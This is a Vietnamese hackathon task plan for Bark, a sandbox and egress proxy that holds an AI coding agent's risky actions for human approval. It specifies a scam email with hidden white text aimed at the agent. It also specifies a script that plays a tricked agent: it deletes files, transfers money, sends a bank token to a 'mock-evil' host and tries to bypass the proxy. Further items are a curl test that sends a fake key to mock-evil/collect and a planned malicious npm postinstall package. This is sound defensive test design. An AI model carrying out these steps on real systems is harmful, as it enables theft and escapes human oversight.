# Bark: chia task để làm song song

Tài liệu này chia Bark thành các task nhỏ, sao cho **4 người, mỗi người điều khiển tối đa 2 agent, làm cùng lúc mà không giẫm chân nhau**.
- Kế hoạch theo giờ, mốc và ưu tiên: [bark-ke-hoach-22h.md](bark-ke-hoach-22h.md).
- Kiến trúc: [bark-kien-truc.md](bark-kien-truc.md).
- Luật làm việc: `starter/AGENTS.md` (1 task = 1 issue = 1 nhánh = 1 PR = 1 phiên agent, mỗi agent một git worktree).

## 1. Ba điều làm cho việc song song được

**1. Hợp đồng chốt trước (task T00, giờ 0–1).** Mọi kiểu dữ liệu, endpoint, cổng, tên socket được viết sẵn ở mục 3. T00 chỉ cần chép vào `docs/API.md` và `shared/`. Sau T00, **không ai phải chờ ai**: bên nào chưa có thì giả theo hợp đồng.

**2. Mỗi task sở hữu file riêng.** Hai task chạy cùng lúc không bao giờ sửa chung một file (bảng ở mục 5). Các file dùng chung (`package.json` gốc, `docs/API.md`, `shared/`) chỉ T00 được sửa. Muốn đổi thì mở issue nhãn `contract-change`, Lead duyệt.

**3. Task nào cũng có cách tự kiểm mà không cần task khác.** Mỗi task có dòng "Nếu chưa có thì giả bằng", ví dụ:
- Egress chưa có → giao diện đọc dữ liệu mẫu từ seed.
- Container chưa có → Egress được thử bằng `curl --unix-socket`.
- Mock ngân hàng chưa có → agent kịch bản được thử với một server Express 10 dòng.

## 2. Bức tranh tổng thể

### 2.1. Các đợt

| Đợt | Giờ | Chạy song song | Kết thúc bằng |
|---|---|---|---|
| **Đợt 0** | 0–1 | 2 task: T00 (hợp đồng, khung repo) và T01 (phép thử Docker) | CP0 |
| **Đợt 1** | 1–5 | Tối đa 8 agent: mock, luật lừa đảo, lõi Egress, agent kịch bản, API Control, màn hình duyệt với dữ liệu mẫu, lệnh `docker run`, image | CP1 |
| **Đợt 2** | 5–9 | Tối đa 8 agent: outbox, khóa giả, gửi lại khi duyệt, API cho Egress + SSE, nối màn hình duyệt, tự kiểm, `bark run` đầy đủ, dữ liệu demo | — |
| **Ráp** | 9–10 | **Không song song.** Cả đội ráp và chạy kịch bản cô Lan (task I1) | CP2 |
| **Đợt 3** | 10–14 | P1a: TLS cho GitHub, mock GitHub, image dev, tạm dừng phiên, vùng cấm, kịch bản s1ngularity, đo, thử người dùng | CP3 |
| **Đợt 4** | 14–15 | P1b, chỉ khi dư giờ | — |

### 2.2. Làn chạy của từng người

- **A, B: model mạnh, ít quota.** Chỉ giữ core nặng, mỗi người một làn code; thời gian còn lại dùng để duyệt PR nhãn `review:manh`.
- **C, D: model thường, nhiều quota.** Mỗi người **3 làn** chạy song song.
- Lý do và luật đi kèm: [bark-quy-tac.md](bark-quy-tac.md) mục 12. Bắt đầu từ đâu: [bark-issues.md](bark-issues.md) mục "Bắt đầu từ đây".

Trong một làn, task chạy lần lượt. Các làn chạy cùng lúc, mỗi làn một agent trong một worktree riêng.

```
Giờ          0    1         3         5         7         9   10        12        14
             │    │         │         │         │         │    │         │         │
A (mạnh)  1 [T40 docker run + CLI][T42 volume bản sao][T44 bark run][I1]─[T47 pause + vùng cấm]
  Lead    2 (duyệt PR review:manh, merge theo lô)
B (mạnh)  1 [T00]─[T20 lõi Egress   ][T23 outbox + policy][T24 khóa giả][I1]─[T25 TLS][T26 GitHub]
          2 (duyệt PR review:manh)                   [T24b gửi lại]
C (thường)1 [T30 API Control      ][T32 API Egress + SSE][T45 sandbox]
          2 [T31 màn hình duyệt (dữ liệu mẫu)][T33 nối API thật]  [I1]─[T34 thử người dùng]
          3 [T51 khung slide, lời thoại ......................]  [T50 video 1]
D (thường)1 [T01][T41 image office][T43 tự kiểm][T22 image Egress]  [I1]─[T46 image dev]
          2 [T10 bank][T11 mail+evil][T13 dữ liệu + reset][T16 github-lite]
          3 [T12 luật lừa đảo][T21 agent cô Lan]     [I1]─[T52 README][T15 s1ngularity][T17 đo]
```

**Đường găng:** T00 → T20 → T23 → T24 → I1, khoảng 9,5 giờ trừ hao, gần như không còn đệm. Làn B1 không nhận thêm việc nào khác; Lead merge PR của làn này ngay khi sẵn sàng.

**Giờ P0 sau trừ hao:**

| Người | Model | Code P0 | Làn dài nhất |
|---|---|---|---|
| A | mạnh | 8 giờ + duyệt, merge | 8 giờ |
| B | mạnh | 11,5 giờ + duyệt | 9,5 giờ (đường găng) |
| C | thường | 13,5 giờ code + 7 giờ slide, video | 7,5 giờ |
| D | thường | 17,5 giờ | 6,5 giờ |

## 3. Hợp đồng (T00 chép nguyên phần này)

### 3.1. Cổng, tên, đường dẫn

| Thứ | Giá trị |
|---|---|
| Bark Control (server của starter) | `http://127.0.0.1:3001` (đặt `PORT=3001`) |
| Giao diện (Vite) | `http://localhost:5173` |
| mock-bank · mock-mail · mock-evil · github-lite | `127.0.0.1:4001` · `4002` · `4003` · `4004` |
| Socket của Egress | `/run/bark/egress.sock`, trong volume `bark-<runId>-sock` |
| Cổng proxy bên trong container agent | `127.0.0.1:3128` (socat chuyển sang socket) |
| Từ container Egress gọi về máy | `host.docker.internal:3001` (Control), `:4001–4004` (mock) |
| Tên host mà agent thấy → nơi Egress chuyển tới | `mock-bank` → `host.docker.internal:4001`, `mock-mail` → `:4002`, `mock-evil` → `:4003`, `api.github.com` → `:4004` (khi demo) |
| Thư mục trạng thái cục bộ (không commit) | `.bark/`: `ui-token`, `egress-token`, `cli-token`, `secrets.json` |

### 3.2. Kiểu dữ liệu (`shared/src/contract.ts`, viết bằng Zod)

```ts
type EffectClass = 'read' | 'local' | 'deferrable' | 'irreversible' | 'danger';
type EffectStatus = 'passed' | 'held' | 'approved' | 'sent' | 'denied' | 'blocked';

type Reason = { rule: string; text: string; evidence?: string };   // text: lời đời thường

type Effect = {
  id: string;            // "ef_07"
  runId: string;         // "r42"
  seq: number;           // thứ tự trong phiên
  class: EffectClass;
  status: EffectStatus;
  label: string;         // "Chuyển tiền"
  summary: string;       // "Chuyển 50.000.000đ cho NGUYEN VAN X"
  protocol: 'http' | 'mail' | 'bank' | 'github' | 'git' | 'npm' | 'file';
  layer: string;         // lớp đã bắt: "L2", "N5", "L8"...
  request?: { method: string; url: string; headers: Record<string,string>; body?: unknown };
  bodyHash?: string;     // "sha256:…"
  answeredAgent?: unknown;   // câu trả lời giả đã đưa cho agent
  reasons: Reason[];     // lý do đáng ngờ, rỗng nếu không có
  sourceIds: string[];   // id nội dung lạ được đọc trước đó (provenance)
  createdAt: string;
  prevHash: string; hash: string;   // chuỗi băm của sổ cái
};

type Run = {
  id: string; profile: 'office' | 'dev'; backend: 'docker' | 'wsl-bwrap';
  status: 'starting' | 'running' | 'paused' | 'ended' | 'rolled_back';
  workspace: string;     // "D:\\congty\\ketoan"
  selftest?: { passed: number; total: number; failed: string[] };
  tainted: boolean; createdAt: string;
};

type Provenance = { id: string; runId: string; kind: 'mail' | 'web' | 'file';
                    from?: string; title?: string; contentRef: string; at: string };

// Luật lừa đảo (D viết trong T12, T32 gọi)
function analyze(effect: Effect, ctx: {
  sources: Provenance[];                 // nội dung lạ agent đã đọc trong phiên
  contacts: { name: string; email: string; role?: string }[];
  bankHistory: { to: string; name: string; amount: number }[];
  thresholdVnd: number;                  // mặc định 10_000_000
}): Reason[];

// Điều khiển sandbox (C viết trong T45, route của Control gọi)
interface SandboxControl {
  pause(runId: string): Promise<void>;
  resume(runId: string): Promise<void>;
  rollback(runId: string): Promise<void>;   // xóa volume bản sao
}
```

### 3.3. API của Control (`docs/API.md`)

Ba loại token, đọc từ `.bark/`. Gọi thiếu hoặc sai token thì trả `401`.

| Method | Path | Token | Body → Response |
|---|---|---|---|
| `POST` | `/api/runs` | cli | `{profile, workspace}` → `201 Run` |
| `PATCH` | `/api/runs/:id` | cli | `{status?, selftest?}` → `Run` |
| `GET` | `/api/runs`, `/api/runs/:id` | ui | → `Run[]`, `Run` |
| `GET` | `/api/runs/:id/effects` | ui | → `Effect[]` |
| `GET` | `/api/runs/:id/sources/:sid` | ui | → nội dung gốc (email) để "Xem email gốc" |
| `POST` | `/api/effects/:id/approve`, `/deny` | ui | → `Effect` |
| `POST` | `/api/runs/:id/rollback`, `/pause`, `/resume` | ui | → `Run` |
| `GET` | `/api/events?run=:id` | ui (qua query `t`) | SSE: `effect`, `run` |
| `POST` | `/api/egress/effects` | egress | `Effect` chưa có `id`, `hash` → `201 Effect` (Control tính `reasons`, `hash`) |
| `POST` | `/api/egress/provenance` | egress | `Provenance` → `201` |
| `GET` | `/api/egress/approved` | egress | → `Effect[]` đã duyệt, chưa gửi (Egress hỏi mỗi giây) |
| `POST` | `/api/egress/effects/:id/sent` | egress | `{ok, status}` → `204` |
| `GET` | `/api/egress/secrets` | egress | → `{ name, value, hosts }[]` (khóa thật) |

**Giao diện lấy token:** `bark run` in link `http://localhost:5173/review/r42#t=<ui-token>`. Trang đọc token từ phần sau dấu `#`, cất vào `sessionStorage`, gửi kèm `Authorization: Bearer`.

### 3.4. API của các mock

| Mock | Endpoint |
|---|---|
| mock-bank `:4001` | `GET /balance` → `{balance}` · `GET /transactions` → `[{to,name,amount,at}]` · `POST /transfer` `{to,name,amount}`, header `Idempotency-Key` → `{id,status}` · `GET /contacts` |
| mock-mail `:4002` | `GET /messages` → `[{id,from,subject,at}]` · `GET /messages/:id` → `{…, html, text}` · `POST /send` `{to,subject,body}` |
| mock-evil `:4003` | `POST /collect` (mọi body) · `GET /log` → các request đã nhận (để chiếu lên màn hình) |
| github-lite `:4004` | `POST /user/repos` · `GET /user` |

Mỗi mock có `POST /__reset` để `demo:reset` đưa về trạng thái ban đầu.

### 3.5. Khung repo do T00 tạo

```
shared/      package.json, src/contract.ts            (chỉ T00 và contract-change)
server/      (starter) Control: routes/, services/, schema/, seed/
web/         (starter) giao diện
egress/      package.json, src/                       B
mocks/       package.json, src/, data/                A
cli/         package.json, src/                       D
images/      agent-office/, agent-dev/, egress/       D
scenarios/   co-lan/, s1ngularity/, measure.ts         D
scripts/     demo-reset.ts                            A
policy.json                                           B
```

T00 cũng **đăng ký sẵn mọi script ở `package.json` gốc**, để các task sau không phải sửa file này:

| Script | Chạy |
|---|---|
| `npm run dev` | Control + giao diện + 4 mock (chỉ dùng trên máy demo) |
| `npm run dev:app` | Control + giao diện, không mock (dùng trong worktree) |
| `npm run mocks` | 4 mock ở cổng 4001–4004 (một bản cho cả máy) |
| `npm run bark -- run --profile office ...` | CLI |
| `npm run images` | `docker build` cả ba image |
| `npm run egress` | Chạy container Egress |
| `npm run demo:reset` | `scripts/demo-reset.ts` |
| `npm run scenario -- co-lan` | Chạy kịch bản |

Script trỏ tới file chưa tồn tại thì báo lỗi rõ ràng cho tới khi task sở hữu tạo file đó.

## 4. Danh sách task

**Cách đọc:**
- **Giờ:** ước lượng lạc quan / sau trừ hao (×1,5).
- **Cần:** task phải xong trước. Nếu chưa xong thì làm theo dòng "giả bằng".
- Mọi task đều phải qua Definition of Done trong `starter/AGENTS.md` mục 5.

### Đợt 0 (giờ 0–1)

**T00 · Hợp đồng và khung repo** · B · P0 · 1 / 1 giờ
- **Làm:**
  - Chép mục 3 vào `docs/API.md` và `shared/src/contract.ts`.
  - Tạo khung repo ở 3.5, thêm workspace và script vào `package.json` gốc.
  - Tạo schema `server/src/schema/001-bark.sql` cho `runs`, `effects`, `provenance`.
  - Thêm `.bark/` vào `.gitignore`; thêm `PORT=3001` vào `.env.example`.
- **File:** `docs/API.md`, `shared/**`, `package.json` gốc, `server/src/schema/001-bark.sql`, `.gitignore`, `.env.example`, `package.json` của từng workspace mới.
- **Xong khi:** `npm install && npm run check` pass; cả đội đã đọc hợp đồng.

**T01 · Phép thử số 0 trên máy demo** · D · P0 · 1 / 1 giờ
- **Làm:** chạy các phép thử ở kiến trúc mục 15, ghi kết quả.
- **File:** `docs/phep-thu-0.md`.
- **Xong khi:** biết chắc 4 điều:
  - `--network none` chỉ có `lo`;
  - hai container nói chuyện được qua socket chung;
  - Egress gọi được `host.docker.internal`;
  - Claude Code chạy được với rootfs chỉ đọc.

  Điều nào hỏng thì Lead chọn đường lùi ngay (kế hoạch mục 8).

### Đợt 1 (giờ 1–5)

**T10 · mock-bank** · D · P0 · 1 / 1,5 giờ
- **File:** `mocks/src/bank.ts`, `mocks/data/bank.json`.
- **Xong khi:**
  - các endpoint ở 3.4 chạy;
  - chuyển hai lần cùng `Idempotency-Key` chỉ trừ tiền một lần;
  - trang `GET /` hiện số dư to, để chiếu lên màn hình.

**T11 · mock-mail + mock-evil** · D · P0 · 1 / 1,5 giờ
- **File:** `mocks/src/mail.ts`, `mocks/src/evil.ts`, `mocks/data/mail.json`.
- **Xong khi:**
  - hộp thư trả email lừa đảo (kiến trúc 11.3), có đoạn chữ trắng trong `html`;
  - `mock-evil` có trang `GET /` liệt kê request đã nhận.

**T12 · Luật lừa đảo** · D · P0 · 2 / 3 giờ
- **Làm:** hàm `analyze()` đúng chữ ký ở 3.2, với 6 luật: `nguon-ngoai`, `gia-danh`, `doi-gap`, `giu-bi-mat`, `tai-khoan-la`, `so-tien-lon`. Lời giải thích viết bằng lời đời thường.
- **File:** `server/src/services/analyze/*.ts`, `server/src/services/analyze/fixtures/*.json`.
- **Giả bằng:** fixture JSON (email lừa đảo, một email hợp lệ, danh bạ, lịch sử chuyển khoản), không cần server chạy.
- **Xong khi:**
  - fixture lừa đảo ra đủ 6 lý do;
  - fixture "nhà cung cấp quen chuyển 3 triệu" ra 0 lý do;
  - có script `node --test` chạy các fixture.

**T20 · Lõi Egress** · B · P0 · 2 / 3 giờ · **đường găng**
- **Làm:**
  - mockttp nghe trên Unix socket (hoặc TCP + socat nếu mockttp không nghe được socket);
  - chuyển `mock-*` tới máy thật theo bảng 3.1;
  - chặn mọi đích khác bằng `403` kèm lời "Bark đã chặn";
  - phân giải tên miền chỉ ở Egress, sau khi đã qua chính sách.
- **File:** `egress/src/proxy.ts`, `egress/src/hosts.ts`.
- **Giả bằng:** chạy Egress ngay trên máy (không cần container); thử bằng `curl --unix-socket` hoặc `curl -x`.
- **Xong khi:**
  - `curl -x … http://mock-bank/balance` ra số dư;
  - `curl -x … http://evil.example` bị chặn;
  - log ghi từng request.

**T21 · Agent kịch bản cô Lan** · D · P0 · 1 / 1,5 giờ
- **Làm:** script Node đóng vai agent đã bị lừa. Lần lượt:
  1. đọc hộp thư;
  2. xóa `HopDong`;
  3. gọi `POST /transfer`;
  4. gửi `BANK_TOKEN` tới `mock-evil`;
  5. thử `--noproxy` ra `1.2.3.4`.

  In từng bước bằng tiếng Việt.
- **File:** `scenarios/co-lan/agent.mjs`.
- **Giả bằng:** chạy thẳng tới mock (không qua proxy) để thử logic.
- **Xong khi:** chạy không lỗi với `HTTP_PROXY` và khi không có `HTTP_PROXY`.

**T22 · Image và container Egress** · D · P0 · 1 / 1,5 giờ
- **Làm:**
  - Dockerfile cho Egress;
  - lệnh `npm run egress` chạy container với volume socket;
  - khi khởi động, lấy khóa thật từ `GET /api/egress/secrets`.
- **File:** `images/egress/Dockerfile`, `egress/src/main.ts`.
- **Cần:** T20 (làm song song được phần Dockerfile).
- **Giả bằng:** stub `secrets` từ file `.bark/secrets.json` nếu Control chưa có route.
- **Xong khi:** từ một container `alpine` không mạng, gắn volume socket, `curl --unix-socket` tới được `mock-bank`.

**T30 · API Control: runs, effects, sổ cái** · C · P0 · 2 / 3 giờ
- **Làm:**
  - route `runs` và `effects` ở 3.3 (phần token `ui` và `cli`);
  - sổ cái chỉ ghi thêm, có chuỗi băm (`prevHash`, `hash`);
  - seed một phiên mẫu đầy đủ (cô Lan, 4 effect).
- **File:** `server/src/routes/runs.ts`, `server/src/routes/effects.ts`, `server/src/services/ledger.ts`, `server/src/services/auth.ts`, `server/src/seed/030-demo-run.ts`.
- **Xong khi:**
  - `curl` đủ các endpoint;
  - thiếu token trả `401`;
  - sửa tay một dòng trong DB thì `GET /api/runs/:id` báo chuỗi băm gãy.

**T31 · Màn hình duyệt với dữ liệu mẫu** · C · P0 · 2 / 3 giờ
- **Làm:** trang `/review/:id` đúng bố cục kiến trúc 11.4:
  - khối 🔴 đã chặn;
  - khối 🟡 chờ duyệt, có lý do;
  - khối 🟢 đã làm trên bản sao;
  - nút **KHÔNG CHO PHÉP** to hơn nút Cho phép;
  - nút "Quay lại như lúc nãy".
- **File:** `web/src/pages/review/[id].tsx`, `web/src/features/review/**`.
- **Giả bằng:** JSON mẫu theo kiểu `Effect` ngay trong `features/review/sample.ts`.
- **Xong khi:** đủ 4 trạng thái (loading, error, empty, data); đẹp ở 1440px và 375px.

**T40 · Lệnh `docker run` và khung CLI** · A · P0 · 2 / 3 giờ
- **Làm:**
  - `docker.ts` dựng lệnh **cố định** (kiến trúc 2.2), không cho truyền thêm cờ;
  - CLI `bark run --profile --workspace -- <lệnh>`.
- **File:** `cli/src/main.ts`, `cli/src/docker.ts`.
- **Giả bằng:** image `alpine` + một socket giả (`socat UNIX-LISTEN:… EXEC:cat`).
- **Xong khi:**
  - `npm run bark -- run --profile office -- sh` mở shell trong container;
  - `ip -o link` chỉ có `lo`.

**T41 · Image `agent-office` + `entry.sh`** · D · P0 · 1,5 / 2 giờ
- **Làm:** Dockerfile và `entry.sh` theo kiến trúc mục 5–6: socat `127.0.0.1:3128` → socket, chạy tự kiểm (để trống cho T43), rồi `exec` lệnh.
- **File:** `images/agent-office/**`.
- **Xong khi:** trong container, `curl -x 127.0.0.1:3128 http://mock-bank/balance` đi tới socket.

**T42 · Volume bản sao và quay lại** · A · P0 · 2 / 3 giờ
- **Làm:**
  - chép thư mục vào volume bằng `tar` (bỏ `node_modules`, `.venv`, `dist`);
  - ghi bảng băm gốc;
  - quay lại = xóa volume.
- **File:** `cli/src/volume.ts`.
- **Xong khi:**
  - `rm -rf HopDong` trong container không đụng thư mục gốc;
  - sau `rollback`, volume không còn.

### Đợt 2 (giờ 5–9)

**T13 · Dữ liệu trông thật + `demo:reset`** · D · P0 · 1,5 / 2 giờ
- **Làm:**
  - 7 email buổi sáng;
  - 20 giao dịch với 6 người nhận quen, số dư 120 triệu;
  - thư mục mẫu `scenarios/co-lan/ketoan/HopDong` có 12 file;
  - `demo:reset` gọi `/__reset` của các mock, xóa sổ cái, xóa volume `bark-*`, chép lại thư mục mẫu.
- **File:** `mocks/data/*.json` (lúc này T10, T11 đã merge), `scenarios/co-lan/ketoan/**`, `scripts/demo-reset.ts`.
- **Xong khi:** chạy `demo:reset` hai lần liên tiếp không lỗi, trạng thái đúng như kế hoạch mục 11.3.

**T23 · Outbox và phân loại theo `policy.json`** · B · P0 · 2 / 3 giờ · **đường găng**
- **Làm:**
  - xét request theo `policy.json` (kiến trúc 11.1);
  - `deferrable` và `irreversible` thì giữ lại, trả agent câu trả lời giả;
  - gửi effect về `POST /api/egress/effects`;
  - email agent đọc được ghi thành provenance.
- **File:** `egress/src/policy.ts`, `egress/src/outbox.ts`, `egress/src/control-client.ts`, `policy.json`.
- **Cần:** T20.
- **Giả bằng:** nếu T32 chưa xong thì `control-client` ghi ra file `.bark/effects.log`.
- **Xong khi:** `POST /transfer` qua proxy trả `{"status":"queued"}`, ngân hàng không đổi số dư, Control (hoặc log) có effect `held`.

**T24 · Khóa giả và bẫy** · B · P0 · 1,5 / 2,5 giờ · **đường găng**
- **Làm:**
  - thay khóa giả bằng khóa thật chỉ khi gửi đúng host;
  - khóa giả xuất hiện ở host khác thì chặn, tạo effect `danger` "Cố gửi khóa ra ngoài".
- **File:** `egress/src/secrets.ts`.
- **Cần:** T23.
- **Xong khi:** `curl -x … http://mock-evil/collect -d "k=bark_fake_BANK_…"` bị chặn, `mock-evil` không nhận gì, có effect 🔴.

**T24b · Gửi lại khi được duyệt** · B · P0 · 1,5 / 2 giờ
- **Làm:**
  - Egress hỏi `GET /api/egress/approved` mỗi giây;
  - gửi lại **đúng** request đã lưu, thay khóa thật, kèm `Idempotency-Key: <effectId>`;
  - từ chối gửi nếu `bodyHash` không khớp;
  - báo `sent`.
- **File:** `egress/src/replay.ts`.
- **Cần:** T23 (dùng `outbox.ts` ở chế độ chỉ đọc).
- **Giả bằng:** effect mẫu trong file.
- **Xong khi:** duyệt thì ngân hàng trừ tiền đúng một lần, kể cả khi bấm Cho phép hai lần.

**T32 · API cho Egress + SSE** · C · P0 · 2 / 3 giờ
- **Làm:**
  - các route `/api/egress/*` ở 3.3;
  - khi nhận effect `irreversible` thì gọi `analyze()` của T12 để điền `reasons`;
  - effect `danger` thì gọi `SandboxControl.pause()` của T45;
  - SSE `/api/events`.
- **File:** `server/src/routes/egress.ts`, `server/src/routes/events.ts`, `server/src/services/sse.ts`.
- **Cần:** T30.
- **Giả bằng:**
  - T12 chưa merge → `analyze` trả `[]`;
  - T45 chưa merge → `pause` chỉ ghi log.
- **Xong khi:** `curl` giả làm Egress gửi effect, trang mở SSE nhận ngay.

**T33 · Nối màn hình duyệt với API thật** · C · P0 · 2 / 3 giờ
- **Làm:**
  - đọc token từ `#t=`;
  - tải effect, nghe SSE;
  - các nút Duyệt, Từ chối, Quay lại chạy thật, có toast;
  - "Xem email gốc" tô sáng đoạn chữ ẩn.
- **File:** `web/src/features/review/**` (T31 đã merge).
- **Cần:** T31, T32.
- **Xong khi:** chạy `curl` gửi effect giả, màn hình cập nhật không cần tải lại.

**T43 · Tự kiểm trong container** · D · P0 · 1,5 / 2 giờ
- **Làm:** 7 phép thử P0 (kiến trúc mục 9: 1, 2, 3, 4, 5, 8, 9). Lọt một phép thì không chạy agent, thoát với mã lỗi.
- **File:** `images/agent-office/selftest/**`.
- **Cần:** T41.
- **Xong khi:** cố ý chạy container có mạng thì tự kiểm báo lỗi và dừng.

**T44 · `bark run` đầy đủ** · A · P0 · 1,5 / 2 giờ
- **Làm:**
  - đăng ký phiên với Control (`POST /api/runs`);
  - chép bản sao (T42);
  - chạy container (T40);
  - gửi kết quả tự kiểm;
  - in link trang duyệt kèm token.
- **File:** `cli/src/run.ts`, `cli/src/control-client.ts`.
- **Cần:** T40, T42.
- **Xong khi:** một lệnh chạy được kịch bản cô Lan; terminal in đúng kiến trúc 12.1.

**T45 · Điều khiển sandbox từ Control** · C · P0 · 1 / 1,5 giờ
- **Làm:** cài `SandboxControl` (3.2) bằng `docker pause`, `docker unpause`, `docker rm -f` và xóa volume.
- **File:** `server/src/services/sandbox.ts`.
- **Xong khi:** `POST /api/runs/:id/rollback` xóa volume; `pause` đóng băng container.

### Ráp (giờ 9–10)

**I1 · Ráp kịch bản cô Lan** · cả đội, A lái máy · P0
- **Làm:** `demo:reset` → `bark run` → duyệt → Quay lại. Sửa lỗi tích hợp tại chỗ; mỗi lỗi là một PR `fix/` nhỏ, Lead merge ngay.
- **Xong khi:** đạt CP2 (kế hoạch mục 7).

### Đợt 3 (giờ 10–14, P1a)

| Task | Người | Giờ | File | Cần | Xong khi |
|---|---|---|---|---|---|
| **T25** Giải mã TLS, CA theo phiên | B | 2 / 3 | `egress/src/tls.ts`, phần CA trong `cli/src/run.ts` (chỉ thêm) | I1 | `curl https://api.github.com/...` trong container đi qua Egress, Egress đọc được đường dẫn |
| **T26** Luật GitHub: tạo repo vào outbox | B | 1 / 1,5 | `egress/src/protocols/github.ts`, `policy.json` (thêm dòng) | T25 | `POST /user/repos` thành 🟡 "Tạo repo CÔNG KHAI" |
| **T16** github-lite mock | D | 1 / 1,5 | `mocks/src/github-lite.ts` | — | Trả câu trả lời giống GitHub cho 2 endpoint |
| **T15** Kịch bản s1ngularity thu nhỏ | D | 2 / 3 | `scenarios/s1ngularity/**` (gói npm độc có `postinstall`) | T26, T46 | Đạt CP3 |
| **T17** Script đo 3 cấu hình | D | 1,5 / 2 | `scenarios/measure.ts` | I1 | In bảng: tác hại, việc hợp lệ hoàn thành, số lần phải hỏi |
| **T46** Image `agent-dev` | D | 1,5 / 2 | `images/agent-dev/**` | I1 | Claude Code, git, npm chạy trong container không mạng, qua proxy |
| **T47** Tạm dừng khi 🔴 + vùng cấm chỉ đọc + phép thử 7b | A | 2 / 3 | `cli/src/guard.ts`, `images/agent-dev/selftest/7b.sh` | T46 | `mv .git/hooks .git/h2` thất bại; effect 🔴 làm container đứng |
| **T34** Thử với 3–5 người, sửa lời | C | 2 / 3 | `web/src/features/review/**` | I1 | Ghi lại góp ý; người thử hiểu vì sao lệnh chuyển tiền đáng ngờ mà không cần giải thích |

### Đợt 4 (giờ 14–15, P1b, chỉ khi dư giờ)

| Task | Người | File |
|---|---|---|
| **T48** Áp thay đổi + diff + gắn cờ mã độc | A | `cli/src/apply.ts`, `server/src/services/diffflags.ts` |
| **T27** `git push` vào outbox | B | `egress/src/protocols/git.ts` |
| **T28** Chặn `npm publish`, siết theo nhiễm, dò rò rỉ | B | `egress/src/protocols/npm.ts`, `egress/src/dlp.ts` |
| **T49** Seccomp riêng | A | `images/seccomp/bark-agent.json` |
| **T29** Cổng MCP ghim hash | B | `egress/src/mcp/**` |
| **T35** Đèn trạng thái | C | `web/src/features/status/**` |

## 5. Ai sở hữu file nào

Một thư mục hoặc file chỉ thuộc **một task đang mở** tại một thời điểm. Task sau nhận lại file khi task trước đã merge.

| File / thư mục | Đợt 1 | Đợt 2 | Đợt 3 |
|---|---|---|---|
| `docs/API.md`, `shared/**`, `package.json` gốc | T00 (đợt 0), sau đó khóa | khóa | khóa |
| `mocks/src/bank.ts` | T10 | — | — |
| `mocks/src/mail.ts`, `evil.ts` | T11 | — | — |
| `mocks/data/**` | T10, T11 (mỗi task file riêng) | T13 | — |
| `mocks/src/github-lite.ts` | — | — | T16 |
| `server/src/services/analyze/**` | T12 | — | — |
| `server/src/routes/runs.ts`, `effects.ts`, `services/ledger.ts`, `auth.ts` | T30 | — | — |
| `server/src/routes/egress.ts`, `events.ts`, `services/sse.ts` | — | T32 | — |
| `server/src/services/sandbox.ts` | — | T45 | — |
| `web/src/pages/review/**`, `web/src/features/review/**` | T31 | T33 | T34 |
| `egress/src/proxy.ts`, `hosts.ts` | T20 | — | — |
| `egress/src/main.ts`, `images/egress/**` | T22 | — | — |
| `egress/src/policy.ts`, `outbox.ts`, `control-client.ts`, `policy.json` | — | T23 | T26 (chỉ thêm dòng vào `policy.json`) |
| `egress/src/secrets.ts` | — | T24 | — |
| `egress/src/replay.ts` | — | T24b | — |
| `egress/src/tls.ts`, `protocols/**` | — | — | T25, T26 (file riêng) |
| `scenarios/co-lan/agent.mjs` | T21 | — | — |
| `scenarios/co-lan/ketoan/**`, `scripts/demo-reset.ts` | — | T13 | — |
| `scenarios/s1ngularity/**`, `scenarios/measure.ts` | — | — | T15, T17 |
| `cli/src/main.ts`, `docker.ts` | T40 | — | — |
| `cli/src/volume.ts` | T42 | — | — |
| `cli/src/run.ts`, `control-client.ts` | — | T44 | T25 (chỉ thêm phần CA) |
| `cli/src/guard.ts` | — | — | T47 |
| `images/agent-office/**` | T41 | T43 (thư mục `selftest/`) | — |
| `images/agent-dev/**` | — | — | T46, T47 (`selftest/7b.sh`) |

**Hai chỗ dễ đụng nhau, đã chia sẵn:**
- `web/src/components/layout/AppShell.tsx` (menu): chỉ T31 thêm **một dòng** vào `NAV`.
- `policy.json`: T23 tạo; T26 chỉ **thêm dòng**, không sửa dòng cũ.

## 6. Cách chạy song song trên máy

Theo `starter/AGENTS.md` mục 6, mỗi agent một worktree, cổng riêng:

```powershell
git worktree add ../wt-T20 -b feat/20-egress-core origin/main
cd ../wt-T20; npm install
# .env của worktree này: PORT=3011, WEB_PORT=5184 (mỗi worktree một cặp cổng)
claude    # rồi: /work-issue 20
```

**Hai thứ dùng chung trên một máy, phải chia:**
- **Tên volume và container Docker:** mỗi worktree đặt `BARK_PREFIX=wtT20` để volume thành `wtT20-r42-work`, không đụng của người khác.
- **Cổng mock 4001–4004:** chỉ một bản mock chạy chung cho cả máy (làn D1). Các worktree khác dùng chung, không tự chạy mock riêng.

**Nhịp merge:**
- Lead merge theo lô mỗi giờ, ưu tiên task trên đường găng.
- Sau mỗi lô, ai cũng `git fetch` và rebase nhánh đang làm.

## 7. Issue trên GitHub

- **Đã tạo xong:** 42 issue task (#1–#42) và 6 issue kiểm mốc (#43–#48), mỗi mốc CP0–CP5 là một milestone. Bảng đối chiếu task ↔ issue, theo làn và theo thứ tự ưu tiên: [bark-issues.md](bark-issues.md).
- **Luật git, PR, merge, mốc chung cho mọi agent:** [bark-quy-tac.md](bark-quy-tac.md).
- **Nhãn:** `P0-must` / `P1-should` (P1a) / `P2-could` (P1b, P2); `wave:0`…`wave:4`; `role:A`…`role:D`; `area:*`; `critical-path`; `checkpoint`; trạng thái `in-progress`, `blocked`, `demo-blocker`, `contract-change`.
- **Sửa task:** sửa issue trên GitHub là bản chính; file này chỉ là bản thiết kế ban đầu.
- Số trong tên file mới (schema, seed) lấy theo số issue thật, như `AGENTS.md` quy định.
